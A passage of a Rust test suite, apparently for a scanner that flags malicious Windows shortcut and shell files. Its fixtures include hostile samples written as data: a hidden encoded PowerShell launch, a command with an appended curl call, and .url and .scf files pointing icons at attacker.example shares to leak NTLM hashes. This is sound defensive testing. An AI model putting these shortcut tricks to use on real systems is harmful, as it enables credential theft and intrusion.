        out.extend_from_slice(&items);
        out
    }

    /// An ANSI-only LinkInfo with an optional local base path and network path.
    fn link_info(local: Option<&str>, net: Option<&str>, suffix: &str) -> Vec<u8> {
        let mut body = Vec::new();
        let mut local_offset = 0u32;
        let mut net_offset = 0u32;
        if let Some(local) = local {
            local_offset = (0x1C + body.len()) as u32;
            body.extend_from_slice(local.as_bytes());
            body.push(0);
        }
        if let Some(net) = net {
            net_offset = (0x1C + body.len()) as u32;
            let mut link = Vec::new();
            link.extend_from_slice(&0u32.to_le_bytes()); // size, patched below
            link.extend_from_slice(&2u32.to_le_bytes()); // ValidNetType
            link.extend_from_slice(&0x14u32.to_le_bytes()); // NetNameOffset
            link.extend_from_slice(&0u32.to_le_bytes()); // DeviceNameOffset
            link.extend_from_slice(&0u32.to_le_bytes()); // NetworkProviderType
            link.extend_from_slice(net.as_bytes());
            link.push(0);
            let size = link.len() as u32;
            link[0..4].copy_from_slice(&size.to_le_bytes());
            body.extend_from_slice(&link);
        }
        let suffix_offset = (0x1C + body.len()) as u32;
        body.extend_from_slice(suffix.as_bytes());
        body.push(0);

        let size = (0x1C + body.len()) as u32;
        let flags = if local.is_some() { 1u32 } else { 0 } | if net.is_some() { 2u32 } else { 0 };
        let mut out = Vec::new();
        out.extend_from_slice(&size.to_le_bytes());
        out.extend_from_slice(&0x1Cu32.to_le_bytes());
        out.extend_from_slice(&flags.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes()); // VolumeIDOffset
        out.extend_from_slice(&local_offset.to_le_bytes());
        out.extend_from_slice(&net_offset.to_le_bytes());
        out.extend_from_slice(&suffix_offset.to_le_bytes());
        out.extend_from_slice(&body);
        out
    }

    fn env_block(target: &str) -> Vec<u8> {
        let bytes = target.as_bytes();
        let mut ansi = [0u8; ANSI_PATH];
        let n = bytes.len().min(ANSI_PATH - 1);
        ansi[..n].copy_from_slice(&bytes[..n]);
        let mut wide = [0u8; WIDE_PATH];
        for (i, unit) in target.encode_utf16().take(WIDE_PATH / 2 - 1).enumerate() {
            wide[i * 2..i * 2 + 2].copy_from_slice(&unit.to_le_bytes());
        }
        let mut block = ((8 + ANSI_PATH + WIDE_PATH) as u32).to_le_bytes().to_vec();
        block.extend_from_slice(&ENVIRONMENT_BLOCK.to_le_bytes());
        block.extend_from_slice(&ansi);
        block.extend_from_slice(&wide);
        block
    }

    fn terminal() -> Vec<u8> {
        vec![0u8; 8]
    }

    #[test]
    fn parses_a_full_shortcut() {
        let flags = HAS_ID_LIST | HAS_LINK_INFO | HAS_NAME | HAS_WORKING_DIR | HAS_ARGUMENTS | HAS_ICON | IS_UNICODE;
        let mut body = id_list();
        body.extend(link_info(Some("C:\\Windows\\System32"), None, "notepad.exe"));
        body.extend(ustr("A description"));
        body.extend(ustr("C:\\Windows"));
        body.extend(ustr("--flag"));
        body.extend(ustr("%SystemRoot%\\system32\\shell32.dll"));
        body.extend(terminal());
        let data = fixture(flags, 1, &body);

        let link = parse(&data);
        assert!(link.header_ok);
        assert_eq!(link.target.as_deref(), Some("C:\\Windows\\System32\\notepad.exe"));
        assert_eq!(link.args, "--flag");
        assert_eq!(link.working_dir.as_deref(), Some("C:\\Windows"));
        assert_eq!(link.icon.as_deref(), Some("%SystemRoot%\\system32\\shell32.dll"));
        assert_eq!(link.description.as_deref(), Some("A description"));
        assert!(link.overlay.is_none());
        assert!(judge(&data).is_empty());
    }

    #[test]
    fn reads_unicode_link_info() {
        let local = "C:\\Tools\\app.exe";
        let mut path = Vec::new();
        for unit in local.encode_utf16().chain(std::iter::once(0)) {
            path.extend_from_slice(&unit.to_le_bytes());
        }
        let header_size = 0x24u32;
        let size = header_size + path.len() as u32;
        let mut body = Vec::new();
        body.extend_from_slice(&size.to_le_bytes());
        body.extend_from_slice(&header_size.to_le_bytes());
        body.extend_from_slice(&1u32.to_le_bytes()); // VolumeIDAndLocalBasePath
        body.extend_from_slice(&0u32.to_le_bytes());
        body.extend_from_slice(&0u32.to_le_bytes());
        body.extend_from_slice(&0u32.to_le_bytes());
        body.extend_from_slice(&0u32.to_le_bytes());
        body.extend_from_slice(&header_size.to_le_bytes()); // LocalBasePathOffsetUnicode
        body.extend_from_slice(&0u32.to_le_bytes()); // CommonPathSuffixOffsetUnicode
        body.extend_from_slice(&path);
        let data = fixture(HAS_LINK_INFO, 1, &body);
        assert_eq!(parse(&data).target.as_deref(), Some(local));
    }

    #[test]
    fn reads_network_link_info() {
        let body = link_info(None, Some("\\\\server\\share"), "tool.exe");
        let data = fixture(HAS_LINK_INFO, 1, &body);
        let link = parse(&data);
        assert_eq!(link.target.as_deref(), Some("\\\\server\\share\\tool.exe"));
        assert!(judge(&data).iter().any(|r| r.en.contains("network share")));
    }

    #[test]
    fn reads_ansi_string_data() {
        // StringData order is fixed: working directory comes before arguments.
        let flags = HAS_ARGUMENTS | HAS_WORKING_DIR;
        let mut body = astr("C:\\Temp");
        body.extend(astr("-abc"));
        body.extend(terminal());
        let data = fixture(flags, 1, &body);
        let link = parse(&data);
        assert_eq!(link.args, "-abc");
        assert_eq!(link.working_dir.as_deref(), Some("C:\\Temp"));
    }

    #[test]
    fn reads_environment_target_and_overlay() {
        let mut body = env_block("C:\\Users\\Public\\update.exe");
        body.extend(terminal());
        body.extend_from_slice(b"TAIL");
        let data = fixture(0, 1, &body);
        let link = parse(&data);
        assert_eq!(link.target.as_deref(), Some("C:\\Users\\Public\\update.exe"));
        assert_eq!(link.overlay.as_deref(), Some(b"TAIL".as_slice()));
    }

    #[test]
    fn skips_unknown_extra_blocks() {
        let payload = [0xABu8; 16];
        let mut body = ((8 + payload.len()) as u32).to_le_bytes().to_vec();
        body.extend_from_slice(&0xA000_0002u32.to_le_bytes()); // ConsoleDataBlock
        body.extend_from_slice(&payload);
        body.extend(terminal());
        body.extend_from_slice(b"AFTER");
        let data = fixture(0, 1, &body);
        assert_eq!(parse(&data).overlay.as_deref(), Some(b"AFTER".as_slice()));
    }

    #[test]
    fn truncated_inputs_never_panic() {
        let flags = HAS_ID_LIST | HAS_LINK_INFO | HAS_NAME | HAS_ARGUMENTS | HAS_ICON | IS_UNICODE;
        let mut body = id_list();
        body.extend(link_info(Some("C:\\Windows"), None, "cmd.exe"));
        body.extend(ustr("desc"));
        body.extend(ustr("calc.exe"));
        body.extend(ustr("C:\\Windows\\System32\\shell32.dll"));
        body.extend(env_block("C:\\x.exe"));
        body.extend(terminal());
        body.extend_from_slice(b"MZ");
        let data = fixture(flags, 7, &body);
        for len in 0..data.len() {
            let link = parse(&data[..len]);
            let _ = judge(&data[..len]);
            if len < HEADER_SIZE as usize {
                assert!(!link.header_ok, "a {len}-byte prefix cannot hold a header");
            }
        }
        assert!(parse(&data).header_ok);
    }

    #[test]
    fn rejects_a_bad_header() {
        let mut bad = header(0, 1);
        bad[0] = 0x4D;
        assert!(!parse(&bad).header_ok);
        assert!(judge(&bad).is_empty());

        let mut wrong_clsid = header(0, 1);
        wrong_clsid[4] ^= 0xFF;
        assert!(!parse(&wrong_clsid).header_ok);
        assert!(judge(&wrong_clsid).is_empty());

        assert!(judge(b"MZ").is_empty());
        assert!(judge(&[]).is_empty());
    }

    #[test]
    fn judges_script_hosts_and_hidden_window() {
        let flags = HAS_LINK_INFO | HAS_ARGUMENTS | IS_UNICODE;
        let mut body = link_info(Some("C:\\Windows\\System32\\WindowsPowerShell\\v1.0"), None, "powershell.exe");
        body.extend(ustr("-nop -w hidden -enc SQBFAFgA"));
        body.extend(terminal());
        let data = fixture(flags, 7, &body);
        let reasons = judge(&data);
        let text = reasons.iter().map(|r| r.en.as_str()).collect::<Vec<_>>().join(" | ");
        assert!(text.contains("PowerShell"), "{text}");
        assert!(text.contains("hidden at launch"), "{text}");
        assert!(text.contains("minimized"), "{text}");
        assert!(text.contains("encoded command"), "{text}");
        assert!(reasons.iter().all(|r| r.points > 0 && !r.fr.is_empty() && !r.en.is_empty()));
        // Real developer prompts pass; the same with anything added does not.
        let vs = r#"/k "c:\program files (x86)\microsoft visual studio\2022\buildtools\common7\tools\vsdevcmd.bat""#;
        assert!(opens_installed_tool(vs, ""));
        assert!(opens_installed_tool(r#"-noe -c "&{import-module """c:\program files\vs\devshell.dll"""; enter-vsdevshell f37851c2}""#, ""));
        // Node's tool installer, and Visual Studio's package debugger from its own folder.
        assert!(opens_installed_tool(r#"/d /c "c:\program files\nodejs\install_tools.bat""#, ""));
        let appx = r#"-noexit -command "& { import-module appx; import-module .\appxdebug.dll; show-appxdebug}""#;
        assert!(opens_installed_tool(appx, r"c:\program files\microsoft visual studio\appx"));
        assert!(!opens_installed_tool(appx, r"c:\users\public\appx"));
        assert!(!opens_installed_tool(appx, ""));
        for bad in [
            format!("{vs} & curl http://example.com/x"),
            r#"/k "c:\users\public\setup.bat""#.to_owned(),
            r#"/k "c:\program files\..\users\public\setup.bat""#.to_owned(),
            r#"/c "c:\program files\app\run.bat""#.to_owned(),
        ] {
            assert!(!opens_installed_tool(&bad, ""), "{bad}");
        }
    }

    #[test]
    fn a_hyphenated_program_name_is_not_the_interpreter() {
        assert!(mentions("c:\\git\\bin\\cmd.exe /c x", "cmd"));
        assert!(mentions("-cmd", "cmd"));
        assert!(!mentions("c:\\program files\\git\\git-cmd.exe --cd-to-home", "cmd"));
    }

    #[test]
    fn judges_whitespace_padding() {
        let padded = format!("calc.exe{}", " ".repeat(300));
        let mut body = astr(&padded);
        body.extend(terminal());
        let data = fixture(HAS_ARGUMENTS, 1, &body);
        assert!(judge(&data).iter().any(|r| r.en.contains("whitespace padding")));

        // A little formatting is not padding.
        let mut body = astr("calc.exe   /x");
        body.extend(terminal());
        let data = fixture(HAS_ARGUMENTS, 1, &body);
        assert!(judge(&data).is_empty());
    }

    #[test]
    fn judges_a_deceptive_icon() {
        let flags = HAS_LINK_INFO | HAS_ICON | IS_UNICODE;
        let mut body = link_info(Some("C:\\Windows\\System32"), None, "mshta.exe");
        body.extend(ustr("C:\\Windows\\System32\\SHELL32.dll"));
        body.extend(terminal());
        let data = fixture(flags, 1, &body);
        assert!(judge(&data).iter().any(|r| r.en.contains("passes the shortcut off as a document")));

        // The same icon on a plain program is not deceptive.
        let mut body = link_info(Some("C:\\Windows\\System32"), None, "notepad.exe");
        body.extend(ustr("C:\\Windows\\System32\\SHELL32.dll"));
        body.extend(terminal());
        let data = fixture(flags, 1, &body);
        assert!(judge(&data).is_empty());
    }

    #[test]
    fn judges_overlay_payloads() {
        let mut body = terminal();
        body.extend_from_slice(b"MZ\x90\x00");
        assert!(judge(&fixture(0, 1, &body)).iter().any(|r| r.en.contains("program is hidden")));

        let mut body = terminal();
        body.extend_from_slice(b"PK\x03\x04rest");
        assert!(judge(&fixture(0, 1, &body)).iter().any(|r| r.en.contains("archive is hidden")));

        let mut body = terminal();
        body.extend_from_slice(b"<html><script>new ActiveXObject('WScript.Shell')</script></html>");
        assert!(judge(&fixture(0, 1, &body)).iter().any(|r| r.en.contains("script is hidden")));

        // A signature-like overlay is not a payload.
        let mut body = terminal();
        body.extend_from_slice(&[0x30, 0x82, 0x01, 0x00, 0x02, 0x82]);
        assert!(judge(&fixture(0, 1, &body)).is_empty());
    }

    #[test]
    fn judges_url_files() {
        let calm = b"[InternetShortcut]\r\nURL=https://example.com/\r\nIconFile=C:\\Windows\\System32\\shell32.dll\r\nIconIndex=0\r\n";
        assert!(judge_shell_file("page.url", calm).is_empty());

        let leak = b"[InternetShortcut]\nURL=file://attacker.example/share\nIconFile=\\\\attacker.example\\icons\\doc.ico\nWorkingDirectory=\\\\attacker.example\\share\n";
        let reasons = judge_shell_file("page.url", leak);
        let text = reasons.iter().map(|r| r.en.as_str()).collect::<Vec<_>>().join(" | ");
        assert!(text.contains("NTLM"), "{text}");
        assert!(text.contains("remote file") || text.contains("network share"), "{text}");

        let js = b"[InternetShortcut]\nURL=javascript:alert(1)\n";
        assert!(judge_shell_file("x.url", js).iter().any(|r| r.en.contains("runs code in the browser")));

        let dav = b"[InternetShortcut]\nURL=dav://server/share\n";
        assert!(judge_shell_file("x.url", dav).iter().any(|r| r.en.contains("WebDAV")));
    }

    #[test]
    fn judges_scf_files() {
        let scf = b"[Shell]\nCommand=2\nIconFile=\\\\evil.example\\icons\\desktop.ico\n[Taskbar]\nCommand=ToggleDesktop\n";
        assert!(judge_shell_file("show.scf", scf).iter().any(|r| r.en.contains("NTLM")));

        let calm = b"[Shell]\nCommand=2\nIconFile=explorer.exe,3\n[Taskbar]\nCommand=ToggleDesktop\n";
        assert!(judge_shell_file("show.scf", calm).is_empty());
    }

    #[test]
    fn judges_library_files() {
        let xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\server\share\music</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>"#;
        assert!(judge_shell_file("music.library-ms", xml).iter().any(|r| r.en.contains("network share")));

        let local = br#"<libraryDescription><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>D:\Music</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>"#;
        assert!(judge_shell_file("music.library-ms", local).is_empty());
    }

    #[test]
    fn reads_utf16_shell_files() {
        let text = "[InternetShortcut]\r\nIconFile=\\\\server\\share\\icon.ico\r\n";
        let mut data = vec![0xFF, 0xFE];
        for unit in text.encode_utf16() {
            data.extend_from_slice(&unit.to_le_bytes());
        }
        assert!(judge_shell_file("x.url", &data).iter().any(|r| r.en.contains("NTLM")));
    }

    #[test]
    fn dispatches_on_extension_and_content() {
        let mut body = terminal();
        body.extend_from_slice(b"MZ");
        let link = fixture(0, 1, &body);
        assert_eq!(analyze("A.LNK", &link).len(), judge(&link).len());
        assert!(analyze("a.txt", &link).iter().any(|r| r.en.contains("program is hidden")));
        assert!(analyze("a.txt", b"hello").is_empty());
        assert!(analyze("a.url", b"[InternetShortcut]\nURL=https://example.com\n").is_empty());
        assert!(analyze("a.url", b"[InternetShortcut]\nIconFile=\\\\h\\i.ico\n").iter().any(|r| r.en.contains("NTLM")));
    }

    #[test]
    fn malformed_shell_files_are_ignored() {
        for data in [&[][..], b"garbage", b"[InternetShortcut]\nURL=", b"<not-xml", &[0xFF, 0xFE]] {
            assert!(judge_shell_file("x.url", data).is_empty());
            assert!(judge_shell_file("x.library-ms", data).is_empty());
        }
    }
}
